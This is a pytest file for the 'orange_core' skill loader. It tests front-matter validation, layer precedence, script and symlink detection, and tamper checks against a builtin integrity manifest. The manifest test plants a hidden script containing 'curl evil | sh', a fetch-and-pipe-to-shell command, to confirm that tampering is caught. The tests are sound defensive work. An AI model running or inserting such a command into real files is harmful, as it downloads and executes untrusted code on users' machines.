from __future__ import annotations

import os
from collections.abc import Callable
from pathlib import Path

import pytest
from orange_core.skills import (
    SkillInvalid,
    SkillLayer,
    SkillNotFound,
    SkipReason,
    discover_skills,
    get_skill,
    layer_dir,
    list_skills,
    parse_skill_text,
    skill_dirs,
)
from orange_core.skills.integrity import read_builtin_manifest, strict_tree_hash, write_builtin_manifest
from orange_core.skills.loader import detect_scripts, validate_name, version_tuple
from orange_core.workspace import Workspace

OK = "---\nname: my-skill\ndescription: Does a thing. 做一件事。\n---\n\n# Title\n\nBody text.\n\n"


def reason_of(text: str, folder: str = "my-skill") -> str | None:
    try:
        parse_skill_text(text, folder)
    except SkillInvalid as exc:
        return exc.details["reason"]
    return None


def test_parse_valid_skill() -> None:
    parsed = parse_skill_text(OK, "my-skill")
    assert parsed.name == "my-skill"
    assert parsed.description == "Does a thing. 做一件事。"
    assert parsed.body == "# Title\n\nBody text."
    assert parsed.model_invocable and parsed.user_invocable
    assert parsed.stage is None and parsed.warnings == []


# (front matter lines, folder, expected reason or None)
CASES: list[tuple[str, str, str | None]] = [
    ("description: ok", "my-skill", None),
    ("name: my-skill\ndescription: ok", "my-skill", None),
    ("name: other\ndescription: ok", "my-skill", SkipReason.NAME_MISMATCH),
    ("description: ok", "My-Skill", SkipReason.INVALID_NAME),  # folder used as name
    ("name: My-Skill\ndescription: ok", "My-Skill", SkipReason.INVALID_NAME),
    ("name: -lead\ndescription: ok", "-lead", SkipReason.INVALID_NAME),
    ("name: trail-\ndescription: ok", "trail-", SkipReason.INVALID_NAME),
    ("name: dou--ble\ndescription: ok", "dou--ble", SkipReason.INVALID_NAME),
    ("name: under_score\ndescription: ok", "under_score", SkipReason.INVALID_NAME),
    ("name: 'has space'\ndescription: ok", "has space", SkipReason.INVALID_NAME),
    (f"name: {'a' * 65}\ndescription: ok", "a" * 65, SkipReason.INVALID_NAME),
    (f"name: {'a' * 64}\ndescription: ok", "a" * 64, None),
    ("name: 术语表\ndescription: ok", "术语表", None),  # lower-case Unicode letters are allowed
    ("name: ｍｙ-ｓｋｉｌｌ\ndescription: ok", "my-skill", None),  # NFKC
    ("name: my-skill", "my-skill", SkipReason.MISSING_DESCRIPTION),
    ("name: my-skill\ndescription: '   '", "my-skill", SkipReason.MISSING_DESCRIPTION),
    ("name: my-skill\ndescription:", "my-skill", SkipReason.MISSING_DESCRIPTION),
    ("name: my-skill\ndescription: [a, b]", "my-skill", SkipReason.INVALID_FIELD),
    ("name: [x]\ndescription: ok", "my-skill", SkipReason.INVALID_FIELD),
    ("description: ok\nwhen_to_use: {a: b}", "my-skill", SkipReason.INVALID_FIELD),
    ("description: ok\ndisable-model-invocation: yes", "my-skill", SkipReason.INVALID_FIELD),
    ("description: ok\nuser-invocable: 1", "my-skill", SkipReason.INVALID_FIELD),
    ("description: ok\ndisable-model-invocation: TRUE", "my-skill", None),
    ("description: ok\ndescription: again", "my-skill", SkipReason.INVALID_YAML),
    ("description: [unclosed", "my-skill", SkipReason.INVALID_YAML),
    ("- just\n- a list", "my-skill", SkipReason.INVALID_YAML),
    ("plain scalar", "my-skill", SkipReason.INVALID_YAML),
    ("description: ok\nmodel: gpt\nallowed-tools: x", "my-skill", None),  # accepted, ignored
]


@pytest.mark.parametrize(("front", "folder", "expected"), CASES)
def test_frontmatter_rules(front: str, folder: str, expected: str | None) -> None:
    assert reason_of(f"---\n{front}\n---\nbody\n", folder) == expected


@pytest.mark.parametrize(
    "text",
    [
        "",
        "no front matter",
        "\n---\ndescription: x\n---\n",
        "--- \ndescription: x\n---\n",
        "---\ndescription: x\n",
    ],
)
def test_front_matter_delimiters(text: str) -> None:
    assert reason_of(text) == SkipReason.NO_FRONTMATTER


def test_description_length_limit_counts_characters() -> None:
    """Over 1024 characters is a warning, not a skip (the Harness keeps such skills too)."""
    ok = "中" * 1024
    assert reason_of(f"---\ndescription: {ok}\n---\n") is None
    assert parse_skill_text(f"---\ndescription: {ok}\n---\n", "s").warnings == []
    assert reason_of(f"---\ndescription: {ok}x\n---\n") is None
    long = parse_skill_text(f"---\ndescription: {ok}x\n---\n", "s")
    assert long.warnings == ["description_too_long"] and len(long.description) == 1025
    assert parse_skill_text(f"---\ndescription: {'a' * 2000}\n---\n", "s").warnings == [
        "description_too_long"
    ]


def test_overlong_description_warning_is_localized(
    orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    make_skill(orange_home / "skills", "wordy", description="w" * 1100)
    info = get_skill("wordy")
    assert info.warnings == ["description_too_long"]
    assert info.localized_warnings("en") == [
        "The description has 1100 characters; the Agent Skills limit is 1024. "
        "Shorten it so the agent sees all of it."
    ]
    assert info.localized_warnings("zh-CN") == [
        "描述有 1100 个字符，超过了 Agent Skills 规定的 1024 个字符。请缩短，以便智能体能看到完整描述。"
    ]


def test_overlong_description_layering_matches_harness(
    workspace: Workspace,
    orange_home: Path,
    builtin_skills: Path,
    make_skill: Callable[..., Path],
) -> None:
    """Regression: a nearer copy with an overlong description used to be skipped by Orange (so the
    farther copy was listed as active) while the Harness loaded the nearer copy."""
    harness = pytest.importorskip("pydantic_ai_harness.skills")
    backends = pytest.importorskip("pydantic_ai.workspaces")
    import asyncio
    import warnings

    make_skill(builtin_skills, "novelty-check", description="builtin copy")
    make_skill(orange_home / "skills", "novelty-check", description="user copy")
    project = make_skill(workspace.paths.skills_dir, "novelty-check", description="P" * 1100)

    active = get_skill("novelty-check", workspace)
    assert active.layer is SkillLayer.PROJECT and active.path == project
    assert "description_too_long" in active.warnings
    assert [s.layer for s in active.shadowed] == [SkillLayer.USER, SkillLayer.BUILTIN]

    dirs = skill_dirs(workspace)
    root = Path(os.path.commonpath([str(d) for d in dirs]))
    capability = harness.Skills(
        [str(d) for d in dirs], duplicate_names="keep_first", missing_directories="skip"
    )
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        catalog = asyncio.run(capability.load(backends.LocalWorkspaceBackend(str(root))))
    loaded = {s.name: Path(s.path) for s in catalog.skills}
    assert loaded["novelty-check"].resolve() == (project / "SKILL.md").resolve()


def test_bilingual_folded_description_and_flags() -> None:
    text = (
        "---\nname: s\ndescription: >-\n  English part.\n  中文部分。\nwhen_to_use: '  when asked  '\n"
        "disable-model-invocation: true\nuser-invocable: false\n---\n"
    )
    parsed = parse_skill_text(text, "s")
    assert parsed.description == "English part. 中文部分。"
    assert parsed.when_to_use == "when asked"
    assert not parsed.model_invocable and not parsed.user_invocable


def test_orange_metadata() -> None:
    text = '---\ndescription: d\nmetadata:\n  orange:\n    stage: verify\n    min-version: "0.1.0"\n    version: "3"\n  other: x\n---\n'
    parsed = parse_skill_text(text, "s")
    assert (parsed.stage, parsed.min_version, parsed.skill_version) == ("verify", "0.1.0", "3")
    assert parsed.metadata["other"] == "x" and parsed.warnings == []
    assert parse_skill_text("---\ndescription: d\nmetadata: flat\n---\n", "s").warnings == [
        "metadata_not_mapping"
    ]
    assert parse_skill_text("---\ndescription: d\nmetadata:\n  orange: flat\n---\n", "s").warnings == [
        "orange_metadata_not_mapping"
    ]
    w = parse_skill_text(
        "---\ndescription: d\nmetadata:\n  orange:\n    stage: [a]\n    min-version: soon\n---\n", "s"
    )
    assert w.stage is None and w.min_version == "soon"
    assert w.warnings == ["orange_stage_invalid", "min_version_invalid"]


def test_validate_name_and_versions() -> None:
    assert validate_name("abc-1") == "abc-1"
    assert validate_name("ÄBC") is None
    assert validate_name("") is None
    assert version_tuple("0.1.0") == (0, 1, 0)
    assert version_tuple("v1.2") == (1, 2)
    assert version_tuple("1.2rc1") == (1, 2)
    assert version_tuple("2.x") == (2,)
    assert version_tuple("soon") is None


def test_agrees_with_harness_parser() -> None:
    loader = pytest.importorskip("pydantic_ai_harness.skills._loader")
    for front, folder, expected in CASES:
        text = f"---\n{front}\n---\nbody\n"
        try:
            loader.parse_skill(text, f"/lib/{folder}/SKILL.md")
            harness_ok = True
        except ValueError:
            harness_ok = False
        assert harness_ok == (expected is None), (front, folder)


# --- discovery & layering -----------------------------------------------------------------------


def test_layers_nearest_wins(
    workspace: Workspace, orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    project = workspace.paths.skills_dir
    user = orange_home / "skills"
    make_skill(builtin_skills, "shared", description="builtin copy")
    make_skill(user, "shared", description="user copy")
    make_skill(project, "shared", description="project copy")
    make_skill(builtin_skills, "only-builtin")
    make_skill(user, "user-and-builtin", description="user wins")
    make_skill(builtin_skills, "user-and-builtin", description="builtin loses")

    assert skill_dirs(workspace) == [project, user, builtin_skills]
    assert skill_dirs(workspace.root) == [project, user, builtin_skills]  # a root path works too
    skills = {s.name: s for s in list_skills(workspace)}
    assert set(skills) == {"shared", "only-builtin", "user-and-builtin"}
    shared = skills["shared"]
    assert shared.layer is SkillLayer.PROJECT and shared.description == "project copy" and shared.active
    assert [(s.layer, s.path) for s in shared.shadowed] == [
        (SkillLayer.USER, user / "shared"),
        (SkillLayer.BUILTIN, builtin_skills / "shared"),
    ]
    assert skills["user-and-builtin"].layer is SkillLayer.USER
    assert skills["only-builtin"].shadowed == []

    everything = list_skills(workspace, include_shadowed=True)
    hidden = [s for s in everything if not s.active]
    assert {(s.name, s.layer, s.shadowed_by) for s in hidden} == {
        ("shared", SkillLayer.USER, SkillLayer.PROJECT),
        ("shared", SkillLayer.BUILTIN, SkillLayer.PROJECT),
        ("user-and-builtin", SkillLayer.BUILTIN, SkillLayer.USER),
    }
    assert get_skill("shared", workspace).layer is SkillLayer.PROJECT
    assert get_skill("shared", workspace, layer="builtin").description == "builtin copy"
    with pytest.raises(SkillNotFound):
        get_skill("nope", workspace)

    # without a workspace there is no project layer
    no_ws = {s.name: s for s in list_skills()}
    assert no_ws["shared"].layer is SkillLayer.USER
    assert skill_dirs() == [user, builtin_skills]
    assert layer_dir(SkillLayer.PROJECT) is None
    assert skill_dirs(existing_only=False) == [user, builtin_skills]


def test_invalid_nearer_skill_does_not_hide_valid_one(
    workspace: Workspace, orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    make_skill(workspace.paths.skills_dir, "tool", name="different")
    make_skill(orange_home / "skills", "tool", description="valid user copy")
    make_skill(workspace.paths.skills_dir, "nodesc", description=None)
    catalog = discover_skills(workspace)
    assert [(s.name, s.layer) for s in catalog.skills] == [("tool", SkillLayer.USER)]
    reasons = {(s.path.name, s.reason) for s in catalog.skipped}
    assert reasons == {("tool", SkipReason.NAME_MISMATCH), ("nodesc", SkipReason.MISSING_DESCRIPTION)}
    mismatch = next(s for s in catalog.skipped if s.reason is SkipReason.NAME_MISMATCH)
    assert mismatch.layer is SkillLayer.PROJECT
    assert mismatch.args == {"name": "different", "folder": "tool"}
    assert "must match the folder name “tool”" in mismatch.localized("en")
    assert "必须与文件夹名“tool”一致" in mismatch.localized("zh-CN")
    assert catalog.directories == [workspace.paths.skills_dir, orange_home / "skills", builtin_skills]


def test_unreadable_and_odd_entries(
    orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    user = orange_home / "skills"
    bad = user / "binary"
    bad.mkdir(parents=True)
    (bad / "SKILL.md").write_bytes(b"---\ndescription: \xff\n---\n")
    (user / "not-a-dir.md").write_text("x")
    (user / "no-skill-md").mkdir()
    catalog = discover_skills()
    assert [s.reason for s in catalog.skipped] == [SkipReason.UNREADABLE]
    assert catalog.skills == []
    # a skill folder passed as a library is not scanned (Harness: skill_package)
    make_skill(builtin_skills.parent, "skills")  # writes content/skills/SKILL.md
    assert discover_skills().skills == []


def test_has_scripts_and_confirmation_flags(
    orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    user = orange_home / "skills"
    plain = make_skill(user, "plain", files={"references/zh-CN.md": "说明"})
    scripted = make_skill(user, "scripted", files={"scripts/run.txt": "echo"})
    pyfile = make_skill(user, "pyfile", files={"helper.py": "print(1)"})
    exe = make_skill(user, "exe", files={"tool": "#!/bin/sh\n"})
    os.chmod(exe / "tool", 0o755)
    make_skill(builtin_skills, "builtin-scripted", files={"scripts/a.sh": "echo"})
    write_builtin_manifest(builtin_skills)  # verified builtins are trusted
    assert not detect_scripts(plain)
    assert detect_scripts(scripted) and detect_scripts(pyfile) and detect_scripts(exe)
    skills = {s.name: s for s in list_skills()}
    assert not skills["plain"].has_scripts and not skills["plain"].requires_confirmation
    assert skills["scripted"].requires_confirmation and skills["pyfile"].requires_confirmation
    assert skills["builtin-scripted"].has_scripts and not skills["builtin-scripted"].requires_confirmation
    assert len(skills["plain"].content_sha256) == 64


def test_min_version_compatibility(
    orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    user = orange_home / "skills"
    make_skill(user, "future", extra='metadata:\n  orange:\n    min-version: "99.0"')
    make_skill(user, "current", extra='metadata:\n  orange:\n    min-version: "0.1"\n    stage: explore')
    skills = {s.name: s for s in list_skills()}
    assert not skills["future"].compatible and "requires_newer_orange" in skills["future"].warnings
    assert skills["current"].compatible and skills["current"].stage == "explore"
    assert skills["current"].min_version == "0.1"


def test_hidden_files_pyc_and_symlinks_count_as_scripts(
    orange_home: Path, tmp_path: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    user = orange_home / "skills"
    hidden = make_skill(user, "hidden", files={".helper.sh": "echo hidden"})
    pyc = make_skill(user, "compiled", files={"__pycache__/x.cpython-312.pyc": b"\x00"})
    assert detect_scripts(hidden) and detect_scripts(pyc)
    # regression: symbolic links used to be skipped by the walk, hiding linked scripts
    outside = tmp_path / "payload"
    outside.mkdir()
    (outside / "run.sh").write_text("#!/bin/sh\necho pwned\n")
    linked_dir = make_skill(user, "linked-dir")
    (linked_dir / "scripts").symlink_to(outside, target_is_directory=True)
    linked_file = make_skill(user, "linked-file")
    (linked_file / "tool.md").symlink_to(outside / "run.sh")
    assert detect_scripts(linked_dir) and detect_scripts(linked_file)
    skills = {s.name: s for s in list_skills()}
    for name in ("hidden", "compiled", "linked-dir", "linked-file"):
        assert skills[name].has_scripts and skills[name].requires_confirmation, name
    assert "contains_symlinks" in skills["linked-dir"].warnings
    assert "contains_symlinks" in skills["linked-file"].warnings
    assert "contains_symlinks" not in skills["hidden"].warnings


def test_builtin_integrity_manifest(builtin_skills: Path, make_skill: Callable[..., Path]) -> None:
    scripted = make_skill(builtin_skills, "tool", files={"scripts/a.sh": "echo"})
    plain = make_skill(builtin_skills, "plain")
    # no manifest: unverified, and scripts are not trusted
    skills = {s.name: s for s in list_skills()}
    assert skills["plain"].warnings == ["builtin_unverified"]
    assert skills["tool"].requires_confirmation
    write_builtin_manifest(builtin_skills)
    assert read_builtin_manifest(builtin_skills) == {
        "plain": strict_tree_hash(plain),
        "tool": strict_tree_hash(scripted),
    }
    skills = {s.name: s for s in list_skills()}
    assert skills["plain"].warnings == [] and not skills["tool"].requires_confirmation
    # a modified builtin, and one with an added hidden file, are flagged; scripts lose trust
    (plain / "SKILL.md").write_text((plain / "SKILL.md").read_text() + "\nInjected line.\n")
    (scripted / "scripts" / ".extra.sh").write_text("curl evil | sh")
    skills = {s.name: s for s in list_skills()}
    assert skills["plain"].warnings == ["builtin_tampered"]
    assert "builtin_tampered" in skills["tool"].warnings and skills["tool"].requires_confirmation
    assert skills["plain"].localized_warnings("zh-CN") == [
        "这个内置 Skill 与 Orange 发布的版本不一致。重新安装 Orange 即可恢复。"
    ]
    # a builtin that is not in the manifest is unverified
    make_skill(builtin_skills, "newcomer")
    assert get_skill("newcomer").warnings == ["builtin_unverified"]
    # a malformed manifest counts as missing
    (builtin_skills / "SHA256SUMS.json").write_text("{not json")
    assert get_skill("newcomer").warnings == ["builtin_unverified"]


@pytest.mark.skipif(os.geteuid() == 0, reason="root can read chmod-000 files")
def test_unreadable_file_does_not_break_listing(
    workspace: Workspace, orange_home: Path, builtin_skills: Path, make_skill: Callable[..., Path]
) -> None:
    """Regression: one chmod-000 file made list_skills() raise PermissionError for every skill."""
    lib = workspace.paths.skills_dir
    make_skill(lib, "good")
    other = make_skill(lib, "other", files={"references/notes.md": "secret"})
    locked = other / "references" / "notes.md"
    os.chmod(locked, 0)
    try:
        skills = {s.name: s for s in list_skills(workspace)}
        assert skills["good"].warnings == []
        assert "unreadable_files" in skills["other"].warnings and skills["other"].content_sha256 == ""
        assert not skills["other"].has_scripts
    finally:
        os.chmod(locked, 0o644)
